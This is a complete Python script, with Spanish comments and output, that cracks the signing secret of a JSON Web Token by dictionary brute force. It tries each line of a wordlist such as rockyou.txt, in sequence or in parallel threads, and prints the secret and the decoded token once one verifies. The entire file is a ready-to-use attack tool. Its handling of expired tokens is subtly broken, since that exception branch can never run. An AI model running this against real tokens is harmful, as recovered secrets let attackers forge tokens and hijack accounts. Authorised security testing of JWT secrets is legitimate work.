import jwt
import sys
import time
from concurrent.futures import ThreadPoolExecutor, as_completed
import argparse

def probar_secreto(jwt_token, secreto):
    """
    Intenta decodificar el JWT con un secreto específico.
    Retorna True si el secreto funciona, False si no.
    """
    try:
        jwt.decode(jwt_token, secreto, algorithms=["HS256", "HS384", "HS512"])
        return True, secreto
    except jwt.InvalidTokenError:
        return False, None
    except jwt.DecodeError:
        return False, None
    except jwt.ExpiredSignatureError:
        # Si vence la firma pero el secreto es válido, también cuenta como éxito
        return True, secreto
    except jwt.InvalidSignatureError:
        return False, None

def fuerza_bruta_paralela(jwt_token, wordlist, max_workers=4):
    """
    Ejecuta fuerza bruta en paralelo con múltiples hilos.
    """
    encriptado = False
    with ThreadPoolExecutor(max_workers=max_workers) as executor:
        # Crear tareas para cada secreto
        futuros = {executor.submit(probar_secreto, jwt_token, secreto.strip()): secreto for secreto in wordlist}
        
        for futuro in as_completed(futuros):
            exitoso, secreto_encontrado = futuro.result()
            if exitoso:
                print(f"\n[+] ¡SECRETO ENCONTRADO! 🔓")
                print(f"[+] El secreto es: {secreto_encontrado}")
                print(f"[+] JWT descifrado: {jwt.decode(jwt_token, secreto_encontrado, algorithms=['HS256', 'HS384', 'HS512'])}")
                return True, secreto_encontrado
            else:
                print(f"[-] Secreto incorrecto: {futuros[futuro].strip()}")
    
    return False, None

def fuerza_bruta_secuencial(jwt_token, wordlist):
    """
    Ejecuta fuerza bruta secuencialmente (útil si sospechas que el secreto está al inicio).
    """
    for secreto in wordlist:
        secreto = secreto.strip()
        print(f"Probando: {secreto}")
        exitoso, secreto_encontrado = probar_secreto(jwt_token, secreto)
        if exitoso:
            print(f"\n[+] ¡SECRETO ENCONTRADO! 🔓")
            print(f"[+] El secreto es: {secreto_encontrado}")
            print(f"[+] JWT descifrado: {jwt.decode(jwt_token, secreto_encontrado, algorithms=['HS256', 'HS384', 'HS512'])}")
            return True, secreto_encontrado
    
    return False, None

def main():
    parser = argparse.ArgumentParser(description="Descifrar secreto de JWT con wordlist")
    parser.add_argument("jwt_token", help="El token JWT a descifrar (entre comillas)")
    parser.add_argument("-w", "--wordlist", default="rockyou.txt", 
                       help="Ruta a la wordlist (por defecto: rockyou.txt)")
    parser.add_argument("-p", "--paralelo", action="store_true",
                       help="Usar fuerza bruta paralela (más rápida)")
    parser.add_argument("-t", "--threads", type=int, default=4,
                       help="Número de hilos para modo paralelo (por defecto: 4)")
    
    args = parser.parse_args()
    
    # Validar token
    if not args.jwt_token.startswith("eyJ"):
        print("[!] El token no parece ser un JWT válido")
        sys.exit(1)
    
    # Intentar cargar wordlist
    try:
        with open(args.wordlist, "r", encoding="latin-1", errors="ignore") as f:
            wordlist = f.readlines()
        print(f"[*] Wordlist cargada: {len(wordlist)} palabras")
    except FileNotFoundError:
        print(f"[!] No se encontró la wordlist: {args.wordlist}")
        sys.exit(1)
    
    print(f"[*] Iniciando fuerza bruta contra JWT...")
    inicio = time.time()
    
    if args.paralelo:
        exitoso, secreto = fuerza_bruta_paralela(args.jwt_token, wordlist, args.threads)
    else:
        exitoso, secreto = fuerza_bruta_secuencial(args.jwt_token, wordlist)
    
    fin = time.time()
    
    if not exitoso:
        print("\n[!] No se encontró el secreto en la wordlist proporcionada.")
        print(f"[*] Tiempo transcurrido: {fin - inicio:.2f} segundos")
    else:
        print(f"[*] Tiempo transcurrido: {fin - inicio:.2f} segundos")

if __name__ == "__main__":
    main()